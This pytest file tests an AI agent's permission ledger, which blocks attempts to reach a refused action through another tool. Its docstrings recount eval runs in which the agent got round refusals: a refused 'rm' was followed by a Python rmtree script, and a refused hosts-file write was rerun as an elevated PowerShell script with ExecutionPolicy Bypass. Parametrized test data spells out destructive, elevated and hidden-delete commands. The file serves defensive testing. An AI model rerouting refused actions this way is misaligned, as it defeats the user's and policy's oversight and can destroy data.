    console = _AskingConsole("Allow once")
    console.background_mode = True
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})

    result = agent._execute_tool("execute_python_file", {"file_path": script})

    assert result["status"] == "denied"
    assert console.questions == []


def test_a_console_that_insists_overrides_a_grant(tmp_path):
    console = _DenyShellConsole()
    agent = _agent(console, tmp_path)
    agent.skill_grant_covers_call = lambda name, args: True
    assert agent._call_is_pre_authorized("run_shell_command", {"command": "pytest"})

    console.insists_on_asking = lambda name, args: "pytest" in args["command"]
    assert not agent._call_is_pre_authorized("run_shell_command", {"command": "pytest"})
    assert agent._call_is_pre_authorized("run_shell_command", {"command": "ls"})


def test_a_preflight_refusal_is_a_step_not_a_denial(tmp_path):
    """A read-first refusal is fixed by reading; the retry must not be blocked."""
    agent = _agent(_DenyShellConsole(), tmp_path)
    agent.policy_refusal_for_call = lambda name, args: (
        {"status": "error", "error": "Read it with read_file before overwriting it"}
        if name == "write_file"
        else None
    )
    agent._execute_tool("write_file", {"file_path": "a.py", "content": "x"})
    assert not agent._denied_effects


def test_a_permission_check_that_crashed_is_not_a_denial(tmp_path, monkeypatch):
    """A crash is not a "no": other routes to the same host stay open."""
    agent = _agent(_DenyShellConsole(), tmp_path)

    def _broken_check(_args):
        raise LookupError("no state for this chat")

    monkeypatch.setitem(
        agent._tools_registry["run_shell_command"], "preflight", _broken_check
    )

    result = agent._execute_tool(
        "run_shell_command", {"command": "curl https://api.github.com/x"}
    )

    assert not agent._denied_effects
    assert agent.ran == []
    assert result["status"] == "error"
    assert result[PERMISSION_CHECK_FAILED] is True


def test_a_refused_call_is_never_offered_as_allow_once(tmp_path, script):
    """The policy gate runs before the reroute question (validate, then ask)."""
    console = _AskingConsole("Allow once")
    agent = _agent(console, tmp_path)
    agent._execute_tool("run_shell_command", {"command": "pytest -q"})
    agent.policy_refusal_for_call = lambda name, args: (
        {"status": "error", "error": "not allowed"}
        if name == "execute_python_file"
        else None
    )

    result = agent._execute_tool("execute_python_file", {"file_path": script})

    assert result["status"] == "error"
    assert console.questions == []


def test_a_policy_refusal_records_the_host_not_the_command(tmp_path):
    agent = _agent(_DenyShellConsole(), tmp_path)
    refused_host = "api.github.com"

    def _policy(tool_name, tool_args):
        if refused_host in str(tool_args.get("command", "")):
            return {"status": "error", "error": "curl is not allowed here"}
        return None

    agent.policy_refusal_for_call = _policy
    agent._execute_tool(
        "run_shell_command", {"command": f"curl https://{refused_host}/x"}
    )

    code = f"import urllib.request\nurllib.request.urlopen('https://{refused_host}')"
    ledger = agent._denied_effects
    assert ledger.conflict("run_python", {"code": code}) is not None
    assert (
        ledger.conflict("run_shell_command", {"command": "curl https://example.com"})
        is None
    )


BLANKET_REFUSAL = (
    "Not run: `{cmd}` needs your approval, and this run can only approve "
    "commands that are safe to run unattended. Run the request interactively "
    "to approve it, or turn on full access."
)


def _refuse_rm(name, args):
    command = str((args or {}).get("command", ""))
    if command.startswith(("rm ", "Remove-Item")):
        return {
            "status": "error",
            "tier": "refuse",
            "error": BLANKET_REFUSAL.format(cmd=command),
        }
    return None


def test_a_refused_rm_cannot_be_rerouted_through_a_python_script(tmp_path, victim):
    """The failing eval run: rm refused, then an rmtree script ran unasked."""
    console = _AskingConsole("Allow once")
    agent = _agent(console, tmp_path)
    agent.policy_refusal_for_call = _refuse_rm
    cleanup = tmp_path / "cleanup.py"
    cleanup.write_text(
        f"import shutil, os\npath = {str(victim)!r}\n"
        "if os.path.exists(path):\n    shutil.rmtree(path)\n"
    )

    refused = agent._execute_tool("run_shell_command", {"command": f"rm -rf {victim}"})
    rerouted = agent._execute_tool("execute_python_file", {"file_path": str(cleanup)})

    assert refused["executed"] is False
    assert rerouted["status"] == "denied"
    assert rerouted["executed"] is False
    assert agent.ran == []
    # A refusal no approval could lift is not offered as "Allow once".
    assert console.questions == []
    assert "was refused" in rerouted["error"]
    assert "the user declined" not in rerouted["error"]
    assert "do not reach it with another tool" in rerouted["error"]


def _hosts_script(tmp_path):
    """The rc17 eval run's reroute: a script that writes the refused file."""
    hosts = tmp_path / "etc" / "hosts"
    hosts.parent.mkdir()
    hosts.write_text("127.0.0.1 localhost\n")
    script = tmp_path / "add-hosts.ps1"
    script.write_text(
        f"Add-Content -Path '{hosts}' -Value \"`r`n127.0.0.1 widgetworks.local\"\n"
    )
    return hosts, script


def _elevated_reroutes(script):
    return [
        f"powershell -NoProfile -ExecutionPolicy Bypass -File {script}",
        f"pwsh -ep bypass {script}",
        f'powershell -Command "Start-Process powershell -ArgumentList '
        f"'-NoProfile -ExecutionPolicy Bypass -File {script}' -Verb RunAs\"",
        f"Start-Process -FilePath powershell -ArgumentList '-File',\"{script}\" "
        "-Verb RunAs -Wait",
    ]


def test_running_a_script_elevated_is_what_the_script_does(tmp_path):
    hosts, script = _hosts_script(tmp_path)
    ledger = DeniedEffects(str(tmp_path))
    ledger.record(
        "run_shell_command",
        _shell(f"Add-Content -Path '{hosts}' -Value x"),
        "refused",
        kinds={NETWORK, PATH},
    )
    for command in _elevated_reroutes(script):
        assert ledger.conflict("run_shell_command", _shell(command)), command


def test_every_spelling_of_running_the_script_is_what_it_does(tmp_path):
    hosts, script = _hosts_script(tmp_path)
    bat = tmp_path / "fix.bat"
    bat.write_text(f"echo 127.0.0.1 widgetworks.local >> {hosts}\n")
    sh = tmp_path / "fix.sh"
    sh.write_text(f"echo '127.0.0.1 widgetworks.local' >> {hosts}\n")
    ledger = DeniedEffects(str(tmp_path))
    ledger.record(
        "run_shell_command",
        _shell(f"Add-Content -Path '{hosts}' -Value x"),
        "refused",
        kinds={NETWORK, PATH},
    )
    for command in [
        f"Start-Process -FilePath {bat} -Verb RunAs",
        f"Start-Process powershell '-File {script}' -Verb RunAs",
        f"Start-Process powershell -ArgumentList @('-File', '{script}')",
        f"Start-Process -F powershell -A '-File {script}'",
        f"powershell -NoProfile -File:{script}",
        f"bash -f -x {sh}",
        f"{bat}",
    ]:
        assert ledger.conflict("run_shell_command", _shell(command)), command


def test_a_shim_named_like_a_script_is_still_its_program(tmp_path):
    effects = effects_of_shell_command("npm.cmd test", str(tmp_path))
    assert Effect(COMMAND, TEST_SUITE) in effects


def test_a_shim_run_by_its_path_keeps_its_command(tmp_path):
    tools = tmp_path / "tools"
    tools.mkdir()
    (tools / "npm.cmd").write_text(
        '@ECHO off\nSETLOCAL\nIF EXIST "%dp0%\\node.exe" (\n  SET "_prog=node"\n)\n'
        "endLocal & goto #_undefined_# 2>NUL || title %COMSPEC%\n"
    )
    shim = tools / "npm.cmd"
    commands = {
        e.target
        for e in effects_of_shell_command(f"{shim} test", str(tmp_path))
        if e.kind == COMMAND
    }
    # The suite it runs, and none of the batch file's own set/if/goto.
    assert commands == {TEST_SUITE}


def test_a_shell_switch_is_not_powershells_value_switch(tmp_path):
    victim = tmp_path / "keep.txt"
    victim.write_text("x")
    script = tmp_path / "run.sh"
    script.write_text(f"rm -f {victim}\n")
    for command in ("bash -ex run.sh", "sh -ex run.sh arg", "bash -f -x run.sh"):
        effects = effects_of_shell_command(command, str(tmp_path))
        assert Effect(SCRIPT, _canonical_in(tmp_path, "run.sh")) in effects, command
        assert Effect(PATH, _canonical_in(tmp_path, "keep.txt")) in effects, command


def test_start_process_reads_every_way_of_passing_the_script(tmp_path):
    spaced = tmp_path / "my scripts"
    spaced.mkdir()
    hosts, _ = _hosts_script(tmp_path)
    script = spaced / "add hosts.ps1"
    script.write_text(f"Add-Content -Path '{hosts}' -Value x\n")
    changed = _canonical_in(tmp_path, str(hosts))
    for command in [
        f'Start-Process powershell -ArgumentList "-File", "{script}" -Verb RunAs',
        f'Start-Process powershell -Verb RunAs -ArgumentList "-NoProfile -File `"{script}`""',
        f"Start-Process powershell -Verb RunAs -WorkingDirectory '{spaced}' "
        "-ArgumentList '-File \"add hosts.ps1\"'",
        f"gsudo powershell -File '{script}'",
        f"start \"\" powershell -File '{script}'",
        f"start /wait powershell -File '{script}'",
    ]:
        effects = effects_of_shell_command(command, str(tmp_path))
        assert Effect(PATH, changed) in effects, command


@pytest.mark.parametrize(
    "command",
    [
        'echo "`date`" && rm keep.txt',
        'x="`cat a.txt`"; rm keep.txt',
        "start /b cmd /c del keep.txt",
        "start /d . cmd /c del keep.txt",
        'start "" /wait cmd /c del keep.txt',
        "gsudo powershell -Command Remove-Item keep.txt",
        "gsudo -u admin cmd /c del keep.txt",
    ],
)
def test_a_launcher_or_backtick_keeps_the_command_it_runs(command, tmp_path):
    effects = effects_of_shell_command(command, str(tmp_path))
    assert Effect(PATH, _canonical_in(tmp_path, "keep.txt")) in effects, command


def test_start_process_writes_where_it_redirects_output(tmp_path):
    effects = effects_of_shell_command(
        "Start-Process notepad -RedirectStandardOutput out.log", str(tmp_path)
    )
    assert Effect(PATH, _canonical_in(tmp_path, "out.log")) in effects


@pytest.mark.parametrize(
    "command", ["Start-Process", "Start-Process powershell -ArgumentList ,"]
)
def test_a_start_process_that_cannot_be_read_is_still_one(command, tmp_path):
    assert effects_of_shell_command(command, str(tmp_path)) == {
        Effect(COMMAND, "start-process")
    }


def test_a_content_value_is_not_a_path_the_command_changes(tmp_path):
    effects = effects_of_shell_command(
        "Add-Content -Path notes.txt -Value 'todo later' -Encoding utf8",
        str(tmp_path),
    )
    changed = {e.target for e in effects if e.kind == PATH}
    assert changed == {_canonical_in(tmp_path, "notes.txt")}


def _canonical_in(folder, name):
    return next(
        e.target
        for e in effects_of_shell_command(f"rm {name}", str(folder))
        if e.kind == PATH
    )


def test_a_refused_write_cannot_be_rerouted_by_running_it_as_admin(tmp_path):
    """rc17: the hosts file was refused, then a script ran with -Verb RunAs."""
    hosts, script = _hosts_script(tmp_path)

    def refuse_hosts(name, args):
        command = str((args or {}).get("command", ""))
        if command.startswith("Add-Content"):
            return {
                "status": "error",
                "tier": "refuse",
                "error": f"Access denied: {hosts} is protected. No approval can grant it.",
            }
        return None

    for command in _elevated_reroutes(script):
        console = _AskingConsole("Allow once")
        agent = _agent(console, tmp_path)
        agent.policy_refusal_for_call = refuse_hosts
        refused = agent._execute_tool(
            "run_shell_command", {"command": f"Add-Content -Path '{hosts}' -Value x"}
        )
        rerouted = agent._execute_tool("run_shell_command", {"command": command})

        assert refused["executed"] is False
        assert rerouted["status"] == "denied", command
        assert rerouted["executed"] is False
        assert agent.ran == []
        assert console.questions == []
        assert "do not reach it with another tool" in rerouted["error"]


def test_a_users_no_is_still_put_to_them_once(tmp_path, victim):
    """Only a policy refusal skips the question; a person's no can be lifted."""
    console = _PersonApprovesConsole(answer=True)
    agent = _agent(console, tmp_path)
    cleanup = tmp_path / "cleanup.py"
    cleanup.write_text(f"import shutil\nshutil.rmtree({str(victim)!r})\n")

    declined = agent._execute_tool("run_shell_command", {"command": f"rm -rf {victim}"})
    allowed = agent._execute_tool("execute_python_file", {"file_path": str(cleanup)})

    assert declined["status"] == "denied"
    assert len(console.rerun_questions) == 1
    assert "You declined" in console.rerun_questions[0]
    assert allowed["status"] == "success"
    assert agent.ran == [("execute_python_file", str(cleanup))]


@pytest.mark.parametrize("names_the_file", [False, True])
def test_a_shape_refusal_that_points_at_another_tool_can_still_be_allowed(
    tmp_path, names_the_file
):
    """`echo … > f` is refused toward write_file; that route must stay open.

    A refusal that doesn't name the file says nothing about it, so the other
    route isn't asked about at all. One that names it is put to the user, and
    "allow once" lets it run: a shape refusal is never a final no.
    """
    console = _PersonApprovesConsole(answer=True)
    agent = _agent(console, tmp_path)
    notes = tmp_path / "notes.txt"

    def _refuse_redirect(name, args):
        if ">" in str((args or {}).get("command", "")):
            named = f" Not writing {notes.name} this way." if names_the_file else ""
            return {
                "status": "error",
                "shell_operators": True,
                "error": "Shell operators (&, >, >>, <) are not allowed." + named,
                "hint": "To write a file, use write_file or edit_file.",
            }
        return None

    agent.policy_refusal_for_call = _refuse_redirect
    writer = tmp_path / "write_notes.py"
    writer.write_text(f"open({str(notes)!r}, 'w').write('hi')\n")

    refused = agent._execute_tool(
        "run_shell_command", {"command": f"echo hi > {notes}"}
    )
    allowed = agent._execute_tool("execute_python_file", {"file_path": str(writer)})

    assert refused["executed"] is False
    assert len(console.rerun_questions) == (1 if names_the_file else 0)
    assert allowed["status"] == "success"
    assert agent.ran == [("execute_python_file", str(writer))]


def test_the_unattended_refusal_gets_the_no_reroute_recovery_prompt():
    assert Agent._is_denial_error(BLANKET_REFUSAL.format(cmd="rm -rf victim_rm"))


# ---------------------------------------------------------------------------
# The loop: per-turn reset, and a recovery prompt that stops inviting reroutes
# ---------------------------------------------------------------------------


def _stub_chat(agent_, *responses):
    queue = list(responses)
    sent: list = []
    chat = MagicMock()

    def _send(messages, *_, **__):
        sent.append([dict(m) for m in messages])
        if not queue:
            raise AssertionError("chat stub ran out of scripted responses")
        resp = MagicMock()
        resp.text = queue.pop(0)
        resp.stats = {}
        return resp

    chat.send_messages = MagicMock(side_effect=_send)
    agent_.chat = chat
    return sent


def _call(name, args):
    return json.dumps({"thought": "next", "tool": name, "tool_args": args})


def _answer(text):
    return json.dumps({"thought": "done", "answer": text})


def test_the_ledger_lasts_one_turn(tmp_path, script, monkeypatch):
    monkeypatch.chdir(tmp_path)
    agent = _agent(_DenyShellConsole(), tmp_path)
    agent.streaming = False

    _stub_chat(
        agent,
        _call("run_shell_command", {"command": "pytest -q"}),
        _call("execute_python_file", {"file_path": script}),
        _answer("Blocked: you declined pytest."),
    )
    agent.process_query("fix it and run the tests")
    assert agent.ran == []

    _stub_chat(
        agent,
        _call("execute_python_file", {"file_path": script}),
        _answer("Ran it."),
    )
    agent.process_query("ok, run run_tests.py")
    assert agent.ran == [("execute_python_file", script)]


def test_a_refusal_gets_a_recovery_prompt_that_does_not_invite_a_reroute(
    tmp_path, monkeypatch
):
    monkeypatch.chdir(tmp_path)
    agent = _agent(_DenyShellConsole(), tmp_path)
    agent.streaming = False
    agent.policy_refusal_for_call = lambda name, args: (
        {"status": "error", "error": "'curl' is not allowed: it reaches the network"}
        if "curl" in str(args.get("command", ""))
        else None
    )
    sent = _stub_chat(
        agent,
        _call("run_shell_command", {"command": "curl https://api.github.com/x"}),
        _answer("I can't reach the API from here."),
    )

    agent.process_query("list the open issues")

    recovery = [
        m["content"]
        for m in sent[-1]
        if m.get("role") == "user" and "TOOL EXECUTION FAILED" in str(m["content"])
    ]
    assert recovery, "the refusal should still reach the recovery step"
    assert "Create a NEW corrected plan" not in recovery[-1]
    assert "do not do the same thing through another tool" in recovery[-1]
    assert "not a no to the task" in recovery[-1]


def test_an_ordinary_error_keeps_the_fix_it_prompt():
    assert not Agent._is_denial_error("FileNotFoundError: no such file 'x.py'")
    assert Agent._is_denial_error("Tool 'run_shell_command' was denied by the user.")
    assert Agent._is_denial_error(
        "Confirmation for 'run_shell_command' timed out after 60 s with no user "
        "response. Execution denied."
    )


def test_cwd_default_is_the_process_cwd(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    assert DeniedEffects().cwd == os.getcwd()


# ---------------------------------------------------------------------------
# A refusal no person made is never reported as the user's decision
# ---------------------------------------------------------------------------

_NOT_IN_SET = (
    "Command 'copy' is not in the developer command set, even with full access "
    "active."
)


class _ApproveAllConsole(AgentConsole):
    """A full-access run: every prompt answers yes, nobody is asked."""

    def confirm_tool_execution(self, tool_name, tool_args):
        return True


def _refuse_program(program: str, reason: str):
    def _policy(tool_name, tool_args):
        command = str((tool_args or {}).get("command", ""))
        if tool_name == "run_shell_command" and command.split()[:1] == [program]:
            return {"status": "error", "error": reason}
        return None

    return _policy


def test_refusing_a_program_does_not_block_the_files_it_named(tmp_path):
    """A refused ``copy`` says nothing about the files; ``cp`` to them must run."""
    agent = _agent(_ApproveAllConsole(), tmp_path)
    agent.policy_refusal_for_call = _refuse_program("copy", _NOT_IN_SET)

    first = agent._execute_tool(
        "run_shell_command",
        _shell(r'copy /Y "src\a.py" "out\a.bak" && git checkout -- src/a.py'),
    )
    retry = agent._execute_tool("run_shell_command", _shell("cp src/a.py out/a.bak"))
    revert = agent._execute_tool(
        "run_shell_command", _shell("git checkout -- src/a.py")
    )

    assert first["executed"] is False
    assert retry["status"] == "success"
    assert revert["status"] == "success"
    assert not agent._denied_effects


def test_a_policy_refusal_naming_the_file_blocks_it_without_blaming_the_user(
    tmp_path,
):
    target = tmp_path / "notes.md"
    reason = f"Refused: rm would delete {target}, which is outside the project."
    agent = _agent(_ApproveAllConsole(), tmp_path)
    agent.policy_refusal_for_call = _refuse_program("rm", reason)

    agent._execute_tool("run_shell_command", _shell(f"rm {target}"))
    rerouted = agent._execute_tool("run_shell_command", _shell(f"mv {target} x.md"))

    assert rerouted["status"] == "denied"
    assert "was refused earlier" in rerouted["error"]
    assert "declined" not in rerouted["error"]
    assert "the user" not in rerouted["error"]
    assert "not a decision anyone made" in rerouted["error"]
    assert agent.ran == []


def test_a_users_no_is_still_reported_as_theirs(tmp_path, script):
    agent = _agent(_DenyShellConsole(), tmp_path)

    agent._execute_tool("run_shell_command", _shell("pytest -q"))
    rerouted = agent._execute_tool("execute_python_file", {"file_path": script})

    assert "the user declined" in rerouted["error"]
    assert "ask the user" in rerouted["error"]


class _UnattendedConsole(_DenyShellConsole):
    """Nothing can ask a person, and the denial reason says so."""

    def confirmation_denied_reason(self, tool_name):
        return (
            f"'{tool_name}' requires explicit user approval and cannot run "
            "unattended."
        )


def test_an_unattended_denial_is_not_called_the_users(tmp_path, script):
    agent = _agent(_UnattendedConsole(), tmp_path)

    first = agent._execute_tool("run_shell_command", _shell("pytest -q"))
    rerouted = agent._execute_tool("execute_python_file", {"file_path": script})

    assert "hint" not in first
    # Still a reroute of the same effect, so it stays blocked.
    assert rerouted["status"] == "denied"
    assert "the user declined" not in rerouted["error"]
    assert "cannot run unattended" in rerouted["error"]


def test_the_lift_question_names_who_refused(tmp_path):
    target = tmp_path / "notes.md"
    console = _PersonApprovesConsole(answer=True)
    agent = _agent(console, tmp_path)
    agent.policy_refusal_for_call = _refuse_program("rm", f"rm may not delete {target}")

    agent._execute_tool("run_shell_command", _shell(f"rm {target}"))
    agent._execute_tool("run_shell_command", _shell(f"mv {target} x.md"))

    question = console.rerun_questions[-1]
    assert "was refused earlier" in question
    assert "You declined" not in question


@pytest.mark.parametrize(
    "reason,target,named",
    [
        (r"would delete C:\Work\Notes.md", r"c:\work\notes.md", True),
        ("would delete /home/u/notes.md", "/home/u/notes.md", True),
        ("notes.md is outside the project", r"c:\work\notes.md", True),
        # Boundaries: a longer name that contains it is a different file.
        ("notes.md.bak is outside the project", r"c:\work\notes.md", False),
        ("mynotes.md is outside the project", r"c:\work\notes.md", False),
        ("Command 'copy' is not allowed", r"c:\work\notes.md", False),
        ("", r"c:\work\notes.md", False),
        # A sentence that ends on the name still names it.
        ("could not delete notes.md.", r"c:\work\notes.md", True),
    ],
)
def test_names_path_matches_the_file_not_a_lookalike(reason, target, named):
    from gaia.agents.base.denied_effects import _names_path

    assert _names_path(reason, target) is named


_RM_NOT_IN_SET = (
    "Command 'rm' is not in the developer command set, even with full access " "active."
)


def test_a_refused_delete_still_guards_its_target(tmp_path):
    """Bypass attempt: ``rm`` is refused as a program, so delete it another way."""
    agent = _agent(_ApproveAllConsole(), tmp_path)
    agent.policy_refusal_for_call = _refuse_program("rm", _RM_NOT_IN_SET)

    agent._execute_tool("run_shell_command", _shell("rm -rf build"))
    moved = agent._execute_tool("run_shell_command", _shell("mv build old"))

    assert moved["status"] == "denied"
    assert "was refused earlier" in moved["error"]
    assert agent.ran == []


def test_a_delete_riding_on_a_refused_line_is_still_guarded(tmp_path):
    """Bypass attempt: hide the delete beside the program that gets refused."""

    def _policy(tool_name, tool_args):
        command = str((tool_args or {}).get("command", ""))
        if command.startswith("copy"):
            return {"status": "error", "error": _NOT_IN_SET}
        if "rm " in command:
            return {"status": "error", "error": _RM_NOT_IN_SET}
        return None

    agent = _agent(_ApproveAllConsole(), tmp_path)
    agent.policy_refusal_for_call = _policy

    agent._execute_tool("run_shell_command", _shell("copy a.txt b.txt && rm c.txt"))
    moved = agent._execute_tool("run_shell_command", _shell("mv c.txt d.txt"))
    copied = agent._execute_tool("run_shell_command", _shell("cp a.txt b.txt"))

    assert moved["status"] == "denied"
    assert copied["status"] == "success"


def test_with_no_way_to_ask_the_policy_every_delete_is_kept(tmp_path):
    """Conservative default: the ledger alone keeps every destructive target."""
    ledger = DeniedEffects(str(tmp_path))
    ledger.record(
        "run_shell_command",
        _shell("copy a.txt b.txt && rm c.txt"),
        _NOT_IN_SET,
        kinds={NETWORK, PATH},
        by_user=False,
        scope_to_reason=True,
    )

    assert ledger.conflict("run_shell_command", _shell("mv c.txt d.txt"))
    assert not ledger.conflict("run_shell_command", _shell("cp a.txt b.txt"))


# ---------------------------------------------------------------------------
# A no is to one action, not to the tool or the task
# ---------------------------------------------------------------------------


_ANOTHER_ACTION = [
    ("pip install pandas", "pip install openpyxl"),
    ("gh issue close 3", "gh issue close 4"),
    ("git push origin main", "git push upstream dev"),
    (
        "powershell -Command \"Expand-Archive -Path 'a.zip' -DestinationPath out\"",
        "powershell -Command \"Expand-Archive -Path 'b.zip' -DestinationPath tmp\"",
    ),
    ("dir /s reports", "dir invoices"),
    ("pip install ./pkg-a", "pip install ./pkg-b"),
    ("pip install ./a/pkg[x]", "pip install ./b/pkg[x]"),
    ("pip install dist/a.whl", "pip install dist/b.whl"),
    ("pip install a/x.whl", "pip install b/x.whl"),
]


@pytest.mark.parametrize("declined, later", _ANOTHER_ACTION)
def test_the_same_program_on_something_else_is_another_action(
    declined, later, tmp_path
):
    assert not _overlaps(
        "run_shell_command",
        _shell(declined),
        "run_shell_command",
        _shell(later),
        tmp_path,
    )


_SAME_ACTION = [
    ("pip install pandas", "pip install --upgrade pandas"),
    ("pip install pandas", "python -m pip install pandas"),
    ("pip install pandas", "pip install pandas openpyxl"),
    ("git push origin main", "git push --force origin main"),
    ("git push origin main", "git push"),
    ("git push", "git push origin main"),
    ("gh issue close 3", 'bash -c "gh issue close 3"'),
    ("git add a.txt", "git add ."),
    ("git add src", "git add src/app.py"),
    ('git commit -m "fix bug"', 'git commit -m "Fix the bug"'),
    ('gh pr create --title "Fix" --body "one"', 'gh pr create -t "A fix" -b "two"'),
    ("pip install pandas", "pip install pandas==2.2"),
    ("pip install pandas>=2", "pip install 'pandas[excel]<3'"),
    ('git commit -am "fix bug"', 'git commit -m "Fix the bug"'),
    ('git commit -sam "fix bug"', 'git commit -m "Fix the bug"'),
    ('git commit -qam "fix bug"', 'git commit -m "Fix the bug"'),
    ("npm install @scope/pkg@1.0", "npm install @scope/pkg"),
    ("pip install ./pkg[excel]", "pip install ./pkg"),
    (r'pip install "C:\My Wheels\pkg[x]"', r'pip install "C:\My Wheels\pkg"'),
    ('git tag -am "v1" v1', 'git tag -m "Release one" v1'),
    ('pip install "./My Wheels/a.whl"', 'pip install "My Wheels/a.whl"'),
    ('pip install "My Wheels/a.whl"', 'pip install "./My Wheels/a.whl"'),
    ("pip install ./w@1/a.whl", "pip install w@1/a.whl"),
    ('pip install "My Wheels/a.whl[x]"', 'pip install "./My Wheels/a.whl"'),
    ("npm install ./w@1/pkg", "npm install w@1/pkg"),
    ("pip install ./dist/a.whl", "pip install dist/a.whl"),
    ("pip install git+https://h/r@v1", "pip install git+https://h/r@v2"),
    (
        "conda install conda-forge/label/dev::numpy=1.26",
        "conda install conda-forge/label/dev::numpy=1.25",
    ),
    (
        "conda install conda-forge/label/dev::numpy=1.26",
        "conda install conda-forge/label/dev::numpy",
    ),
    ("npm install alias@npm:@scope/pkg@1", "npm install alias@npm:@scope/pkg@2"),
    ("pip install dist/a.whl", "pip install ./dist/a.whl"),
    ("pip install git+ssh://git@h/r@v1", "pip install git+ssh://git@h/r@v2"),
    ("pip install pkg@https://h/a.whl", "pip install pkg@https://h/b.whl"),
    ("npm install file:./w@1/a.zip", "npm install file:./w@2/a.zip"),
]

#: Two different local package files stay one action once either is declined.
#: A file name can hold spaces, ``@`` and version-like text, so telling two
#: files apart reliably also lets the same file through under another spelling.
_DIFFERENT_FILES_STILL_ONE_ACTION = [
    (r'pip install "C:\My Wheels\a.whl"', r'pip install "C:\My Wheels\b.whl"'),
    ('pip install "My Wheels/a.whl"', 'pip install "My Wheels/b.whl"'),
    ("pip install w@1/a.whl", "pip install w@1/b.whl"),
    ("pip install w@1/a.whl", "pip install w@2/a.whl"),
    ("npm install foo@./foo-1.0.0.tar.gz", "npm install foo@./foo-2.0.0.tar.gz"),
    ("yarn add foo@./foo-1.tar.gz", "yarn add foo@./foo-2.tar.gz"),
    ("pip install pkg@dist/pkg-1.0.tar.gz", "pip install pkg@dist/pkg-2.0.tar.gz"),
]


@pytest.mark.parametrize("declined, later", _DIFFERENT_FILES_STILL_ONE_ACTION)
def test_a_declined_package_file_also_covers_another_file(declined, later, tmp_path):
    args = ("run_shell_command", _shell(declined), "run_shell_command", _shell(later))
    assert _overlaps(*args, tmp_path)


#: Review probes: other spellings of one file, ``name @ path`` references,
#: extras, markers, archive-looking pins, channel labels, aliases, and ``-m``
#: switches that are not a commit message.
_PROBES = [
    ('pip install "./w@1/a.whl"', 'pip install "w@1/a.whl"'),
    ("pip install ./a/../a/pkg.whl", "pip install ./a/pkg.whl"),
    (r"pip install .\A\PKG.whl", "pip install ./a/pkg.whl"),
    (r'pip install "C:\My Wheels\a.whl"', 'pip install "c:/my wheels/x/../a.whl"'),
    (r'pip install "C:\My Wheels\a.whl"', r'pip install "C:\My Wheels\a.WHL"'),
    (
        'pip install "./My Wheels/a.whl"',
        'python -m pip install --force-reinstall "My Wheels/a.whl"',
    ),
    (r'pip install ".\My Wheels\a.whl"', 'pip install "My Wheels/a.whl"'),
    ("pip install dist/./a.whl", "pip install dist/../dist/a.whl"),
    ("pip install w@1/a.whl", r"pip install .\w@1\a.whl"),
    ("pip install -e .[dev]", "pip install -e ."),
    ("pip install a.whl[x]", "pip install a.whl"),
    (
        'uv pip install "pkg @ ./dist/pkg.whl"',
        'uv pip install "pkg[cli] @ ./dist/pkg.whl"',
    ),
    (
        'pip install "pkg @ ./dist/pkg.whl"',
        "pip install \"pkg @ ./dist/pkg.whl ; python_version>'3'\"",
    ),
    ('pip install "pkg @ ./dist/pkg.whl"', "pip install pkg"),
    ("pip install pkg@./dist/pkg.whl", "pip install pkg"),
    ("npm install foo@./foo-1.0.0.tar.gz", "npm install foo"),
    ("pnpm add foo@./foo-1.zip", "pnpm add foo"),
    ("pip install 'dist/a 1.whl'", "pip install dist/a"),
    ("pip install numpy==1.0.zip", "pip install numpy"),
    ("pip install pkg==1.0.tar.gz", "pip install pkg"),
    ("pip install numpy>=1.whl", "pip install numpy<2.whl"),
    ("npm install pkg@latest.zip", "npm install pkg"),
    ("conda install numpy=1.2=py_0.tar.bz2", "conda install numpy"),
    ("conda install conda-forge::numpy=1.26", "conda install conda-forge::numpy"),
    ("pip install pkg@git+https://h/r@v1", "pip install pkg@git+https://h/r@v2"),
    ('pip install "pkg @ https://h/a.whl"', 'pip install "pkg @ https://h/b.whl"'),
    ("npm install file:./pkg", "npm install file:../pkg"),
    ("npm install git@github.com:org/repo", "npm install git@github.com:other/repo"),
    ("npm install github:org/repo@v1", "npm install github:org/repo@v2"),
    ("npm install @scope/pkg@1.0", "npm install @scope/other"),
    ('git commit -am "fix bug"', 'git commit -a -m "Fix the bug"'),
    ('git commit -AM "fix bug"', 'git commit -m "Fix the bug"'),
    ('git commit -sam "fix bug"', 'git commit --message "Fix the bug"'),
    ('git commit -am "fix bug"', "git push"),
    # A value-taking flag first swallows the rest of its word: no message follows.
    ("git commit -F custom a.py", "git commit -Fcustom a.py b.py"),
    ("git commit -Cupstream a.py b.py", "git commit -C upstream a.py"),
    ("git commit -Fm a.py b.py", "git commit --file=m a.py"),
    ("git commit -Sm a.py b.py", "git commit -S a.py"),
    ("git commit -um a.py b.py", "git commit -u a.py"),
    # After a bare ``--`` every word is a path, ``-am`` included.
    ("git commit -- -am a.py b.py", "git commit a.py"),
    ("git commit -- -am a.py b.py", "git commit --am a.py -m b.py"),
    ("git checkout -qm main -- src", "git checkout main"),
    ("git branch -fm old new", "git branch old"),
]


_MAIN_TEXT_FLAGS = frozenset({"--message", "--title", "--body", "--comment", "--notes"})
_MAIN_SHORT_TEXT_FLAGS = {"git": frozenset({"-m"}), "gh": frozenset({"-m", "-b", "-t"})}
_MAIN_VERSION_PIN = re.compile(r"[\[<>=!~;@ ]")


def _without_text_values_on_main(family, rest):
    flags = _MAIN_TEXT_FLAGS | _MAIN_SHORT_TEXT_FLAGS.get(
        family.split(" ")[0], frozenset()
    )
    kept = []
    skip = False
    for word in rest:
        if skip:
            skip = False
        elif word.lower() in flags:
            skip = True
        else:
            kept.append(word)
    return kept


def _unpinned_on_main(word):
    return word[:1] + _MAIN_VERSION_PIN.split(word[1:], maxsplit=1)[0]


def _blocked_on_main(*args):
    """The matcher as main had it (cca639f8e4), the bar no pair may fall below."""
    with (
        patch.object(
            denied_effects, "_without_text_values", _without_text_values_on_main
        ),
        patch.object(denied_effects, "_unpinned", _unpinned_on_main),
    ):
        return _overlaps(*args)


_EVERY_PAIR = (
    _SAME_ACTION + _ANOTHER_ACTION + _DIFFERENT_FILES_STILL_ONE_ACTION + _PROBES
)


@pytest.mark.parametrize(
    "declined, later",
    _EVERY_PAIR + [(later, declined) for declined, later in _EVERY_PAIR],
)
def test_nothing_main_blocked_now_slips_through(declined, later, tmp_path):
    args = ("run_shell_command", _shell(declined), "run_shell_command", _shell(later))
    if _blocked_on_main(*args, tmp_path):
        assert _overlaps(*args, tmp_path)


@pytest.mark.parametrize(
    "declined, later",
    [
        ("git checkout -qm main -- src", "git checkout main"),
        ("git checkout main", "git checkout -qm main -- src"),
